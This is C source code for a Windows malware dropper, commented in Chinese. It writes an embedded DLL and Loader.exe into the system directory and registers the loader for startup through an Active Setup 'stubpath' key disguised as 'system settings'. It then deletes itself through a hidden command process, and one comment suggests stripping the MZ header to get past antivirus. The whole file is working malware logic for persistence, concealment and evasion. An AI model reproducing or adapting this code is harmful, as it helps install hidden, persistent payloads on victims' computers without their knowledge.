#include<windows.h>
#include "resource.h"
/////////////////////////////////////////
//宏定义部分
////////////////////////////////////////
#define DLLNAME "\\Dll.dll"
#define LOADER	"\\Loader.exe"

/////////////////////////////////////
//函数声明部分
/////////////////////////////////////

//释放DLL和Loader
BOOL Release2File(const char* fname,HRSRC hRsrc);
//写注册表实现自启动
BOOL Write2Register(const char* fname);
//自删除
BOOL SelfDelete();

int main()
{
	char fname[MAX_PATH]={0};

	char path[MAX_PATH]={0};
	GetSystemDirectoryA(path,MAX_PATH);
	//GetCurrentDirectory(MAX_PATH,path);

	//释放DLL和Loader
	memset(fname,0,sizeof(fname));
	memcpy(fname,path,strlen(path));
	strcat(fname,DLLNAME);
	HRSRC hRsrc = FindResource(NULL,MAKEINTRESOURCE(IDR_DLL1),TEXT("DLL"));
	Release2File(fname,hRsrc);
	//DebugBreak();
	memset(fname,0,sizeof(fname));
	memcpy(fname,path,strlen(path));
	strcat(fname,LOADER);
	hRsrc = FindResource(NULL,MAKEINTRESOURCE(IDR_EXE1),TEXT("EXE"));
	Release2File(fname,hRsrc);

	//写注册表实现自启动
	Write2Register(fname);

	//删除此母体
	SelfDelete();

	return TRUE;
}


//////////////////////////////////////////////////////////////////
//释放DLL和Loader
//REM：有一种思路：不释放前几个字节，然后自己填进去MZ头，可过杀软
//////////////////////////////////////////////////////////////////
BOOL Release2File(const char* fname,HRSRC hRsrc)
{
	//hRsrc是在main()中调用FindResource()得到
	if(hRsrc==NULL)
	{
		return FALSE;
	}

	//获取资源大小
	DWORD dwSize = SizeofResource(NULL,hRsrc);
	if(dwSize==0)
	{
		return FALSE;
	}

	//加载资源
	HGLOBAL gl=LoadResource(NULL,hRsrc);
	if(gl==NULL)
	{
		return FALSE;
	}

	//锁定资源
	LPVOID lp = LockResource(gl);
	if(lp==NULL)
	{
		return FALSE;
	}
	
	//为数据分配空间
	LPBYTE p = (LPBYTE)GlobalAlloc(GPTR,dwSize);

	//复制资源数据
	CopyMemory((LPVOID)p,lp,dwSize);

	HANDLE fp = CreateFileA(fname,GENERIC_WRITE,0,NULL,CREATE_ALWAYS,0,NULL);
	if (fp == INVALID_HANDLE_VALUE)
    {
        DWORD error = GetLastError();  // 失败后立即保存错误
        return FALSE;
    }


	DWORD dwWritten;
	if(!WriteFile(fp,(LPVOID)p,dwSize,&dwWritten,NULL))
	{
		return FALSE;
	}

	//关闭句柄
	CloseHandle(fp);
	//释放内存
	FreeResource(gl);

	return TRUE;
}

/////////////////////////////////////////////////////////////////
//写注册表实现自启动
/////////////////////////////////////////////////////////////////
BOOL Write2Register(const char* fname)
{
	HKEY hKey;
	RegCreateKeyA(HKEY_LOCAL_MACHINE,"SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{NS517-0XQO-SKETCHER-19901117-GMAILCOM}",&hKey);
	RegSetValueA(hKey,NULL,REG_SZ,"系统设置",strlen("系统设置"));
	RegSetValueExA(hKey,"stubpath",0,REG_EXPAND_SZ,(BYTE*)fname,strlen(fname));
	RegCloseKey(hKey);
	return TRUE;
}

/////////////////////////////////////////////
//自删除
////////////////////////////////////////////
BOOL SelfDelete(void)
{
	char szModule[MAX_PATH];
	char szComspec[MAX_PATH];
	char szParams[MAX_PATH];

	if(GetModuleFileNameA(NULL,szModule,MAX_PATH)!=0&&GetShortPathNameA(szModule,szModule,MAX_PATH)!=0&&GetEnvironmentVariableA("COMSPEC",szComspec,MAX_PATH)!=0)
	{
		//设置命令参数
		lstrcpyA(szParams," /c del ");
		lstrcatA(szParams,szModule);
		lstrcatA(szParams," > nul");
		lstrcatA(szComspec,szParams);

		//填充结构体
		STARTUPINFOA si = {0};
		PROCESS_INFORMATION pi={0};
		si.cb=sizeof(si);
		si.dwFlags=STARTF_USESHOWWINDOW;
		si.wShowWindow=SW_HIDE;

		//为程序设置实时优先级
		SetPriorityClass(GetCurrentProcess(),REALTIME_PRIORITY_CLASS);
		SetThreadPriority(GetCurrentThread(),THREAD_PRIORITY_TIME_CRITICAL);

		//创建远程进程
		if(CreateProcessA(0,szComspec,0,0,0,CREATE_SUSPENDED|DETACHED_PROCESS,0,0,&si,&pi))
		{
			//暂停一直到该程序退出再执行
			SetPriorityClass(pi.hProcess,IDLE_PRIORITY_CLASS);
			SetThreadPriority(pi.hThread,THREAD_PRIORITY_IDLE);

			//以低级别恢复批处理
			ResumeThread(pi.hThread);

			return TRUE;
		}else{
			SetPriorityClass(GetCurrentProcess(),NORMAL_PRIORITY_CLASS);
			SetThreadPriority(GetCurrentThread(),THREAD_PRIORITY_NORMAL);
		}
	}
	return FALSE;
}